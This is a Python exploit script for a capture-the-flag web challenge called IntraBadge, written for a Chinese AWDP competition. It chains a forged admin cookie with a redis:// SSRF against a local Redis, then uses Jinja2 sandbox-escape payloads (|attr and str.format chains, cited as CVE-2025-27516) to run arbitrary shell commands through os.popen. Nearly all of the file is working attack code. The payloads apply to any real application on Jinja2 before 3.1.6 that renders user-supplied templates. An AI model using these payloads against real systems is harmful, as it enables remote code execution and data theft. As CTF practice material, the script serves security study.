#!/usr/bin/env python3
"""
IntraBadge — 第三届「长城杯」网数智安全大赛（防护赛）半决赛 AWDP Web
攻击脚本（两阶段）
  阶段一：redis:// scheme SSRF，读本地 Redis 指定 key 并回显
  阶段二：Jinja2 |attr 沙箱逃逸 RCE（CVE-2025-27516，要求 Jinja2 < 3.1.6）

依据：
  附件源码 app.py / utils.py（CTF-Archives/2025-CCB-CISCN-Semis → IntraBadge.zip）
  题解 https://xz.aliyun.com/news/91812

用法：
  python IntraBadge_exp.py http://TARGET:5000
  python IntraBadge_exp.py http://TARGET:5000 --cmd "cat /flag"
"""
import argparse
import re
import sys

import requests

TIMEOUT = 8


def build_session(target: str, user: str) -> requests.Session:
    """safe_key() 只做规范化不做鉴权，Cookie 里直接给 user=admin 即是 admin。"""
    s = requests.Session()
    s.cookies.set("user", user)
    s.headers.update({"User-Agent": "IntraBadge-exp/1.0"})
    return s


def set_template(s: requests.Session, target: str, tpl: str):
    return s.post(f"{target}/template", data={"tpl": tpl}, timeout=TIMEOUT)


def set_avatar_url(s: requests.Session, target: str, url: str):
    return s.post(f"{target}/avatar", data={"avatar_url": url}, timeout=TIMEOUT)


def refresh_avatar(s: requests.Session, target: str):
    return s.post(f"{target}/avatar/refresh", timeout=TIMEOUT)


def get_preview(s: requests.Session, target: str) -> str:
    return s.get(f"{target}/preview", timeout=TIMEOUT).text


def stage1_redis_ssrf(s, target, key="flag") -> str:
    """POST /avatar 存 redis:// URL → POST /avatar/refresh 触发 fetch_resource
    → 值落 avatarbin:<user> → 模板 {{ avatar_raw_text() }} 打印。"""
    set_avatar_url(s, target, f"redis://127.0.0.1:6379/0/{key}")
    refresh_avatar(s, target)
    set_template(s, target, "{{ avatar_raw_text() }}")
    return get_preview(s, target)


def stage2_ssti_rce(s, target, cmd="cat /flag") -> str:
    """|attr 绕过 SandboxedEnvironment：原生 getattr 取到的 str/函数属性未经沙箱包装。"""
    payload = (
        '{{ avatar_raw_text|attr("__globals__")'
        '|attr("__getitem__")("os")'
        f'|attr("popen")("{cmd}")'
        '|attr("read")() }}'
    )
    set_template(s, target, payload)
    return get_preview(s, target)


def stage2b_format_escape(s, target, cmd="cat /flag") -> str:
    """备选链：str.format 的属性遍历（CVE-2024-56326 同源思路）。"""
    payload = (
        '{{ "{0.__globals__[os].popen(' + cmd +
        ').read()}" | attr("format")(avatar_raw_text) }}'
    )
    set_template(s, target, payload)
    return get_preview(s, target)


def main() -> int:
    ap = argparse.ArgumentParser(description="IntraBadge AWDP exploit")
    ap.add_argument("target", nargs="?", default="http://127.0.0.1:5000")
    ap.add_argument("--user", default="admin", help="Cookie: user 的值（默认 admin）")
    ap.add_argument("--key", default="flag", help="阶段一读取的 Redis key（默认 flag）")
    ap.add_argument("--cmd", default="cat /flag", help="阶段二执行的命令")
    args = ap.parse_args()
    target = args.target.rstrip("/")

    s = build_session(target, args.user)
    hit = re.compile(r"flag\{[^}]*\}")

    html = stage1_redis_ssrf(s, target, args.key)
    if m := hit.search(html):
        print(f"[+] flag via redis:// SSRF: {m.group(0)}")
        return 0
    print("[-] 阶段一未命中（flag 不在 Redis 的该 key 下）")

    for name, fn in (("|attr", stage2_ssti_rce), ("str.format", stage2b_format_escape)):
        html = fn(s, target, args.cmd)
        if m := hit.search(html):
            print(f"[+] flag via Jinja2 escape ({name}): {m.group(0)}")
            return 0
        print(f"[-] {name} 链未命中")

    print("[!] 全部链未命中。常见原因：")
    print("    1) Jinja2 >= 3.1.6（do_attr 已修，沙箱逃逸失效）")
    print("    2) flag 不在 /flag 且 Redis key 名不同（先用 --key 试 session/tpl/服务名）")
    print("    3) /avatar/file 对 ctype 有 image/* 校验，但 /preview 的闭包不校验，回显仍应成立")
    print(html[:2000])
    return 1


if __name__ == "__main__":
    sys.exit(main())
